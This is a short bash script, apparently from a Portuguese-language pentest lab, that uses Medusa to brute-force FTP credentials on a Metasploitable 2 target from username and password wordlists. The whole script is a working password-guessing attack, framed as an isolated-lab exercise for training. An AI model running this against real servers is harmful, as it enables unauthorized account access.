#!/bin/bash
# Cenario 1 - Forca bruta em FTP (Metasploitable 2) com Medusa
# Uso: ./02-ftp-bruteforce.sh <IP_DO_ALVO>

ALVO="${1:-192.168.56.101}"

echo "[*] Iniciando forca bruta FTP contra $ALVO (laboratorio isolado)..."
medusa -h "$ALVO" -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp -t 4 -f
